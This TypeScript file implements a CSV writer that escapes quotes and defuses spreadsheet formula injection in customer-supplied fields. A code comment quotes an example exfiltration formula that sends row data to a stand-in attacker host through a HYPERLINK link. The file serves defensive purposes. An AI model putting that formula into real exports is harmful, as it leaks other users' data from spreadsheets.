// Minimal RFC 4180 CSV writer. Caller prepends the UTF-8 BOM if Excel on
// Windows must render non-ASCII.

// Excel, LibreOffice and Google Sheets run a cell as a formula when it starts with one of
// these. Customer-controlled text (names, addresses, notes) reaches admin exports, so a
// name like =HYPERLINK("https://evil.example/?"&A2,"Open") would leak other rows (#764).
const FORMULA_TRIGGER_CHARACTERS = new Set(['=', '+', '-', '@', '\t', '\r'])
const PLAIN_NUMBER_PATTERN = /^[+-]?\d+(\.\d+)?$/

function neutralizeSpreadsheetFormula(cellText: string): string {
  const firstCharacter = cellText.charAt(0)
  if (!FORMULA_TRIGGER_CHARACTERS.has(firstCharacter)) return cellText
  // "-5.00" is a value, not a formula: keep money columns numeric in the spreadsheet.
  if (PLAIN_NUMBER_PATTERN.test(cellText)) return cellText
  // OWASP CSV-injection guidance: a leading apostrophe makes the cell literal text.
  return `'${cellText}`
}

export function escapeCsvCell(value: unknown): string {
  if (value === null || value === undefined) return ''
  const stringValue =
    typeof value === 'string' ? neutralizeSpreadsheetFormula(value) : String(value)
  const needsQuoting = /[",\r\n]/.test(stringValue)
  if (!needsQuoting) return stringValue
  const escapedQuotes = stringValue.replace(/"/g, '""')
  return `"${escapedQuotes}"`
}

export function buildCsvRow(cells: readonly unknown[]): string {
  return cells.map(escapeCsvCell).join(',')
}

// Empty `rows` still yields the header line so downloads aren't "broken".
export function buildCsvDocument(
  headers: readonly string[],
  rows: readonly (readonly unknown[])[],
): string {
  const lines = [buildCsvRow(headers), ...rows.map(buildCsvRow)]
  return lines.join('\r\n')
}
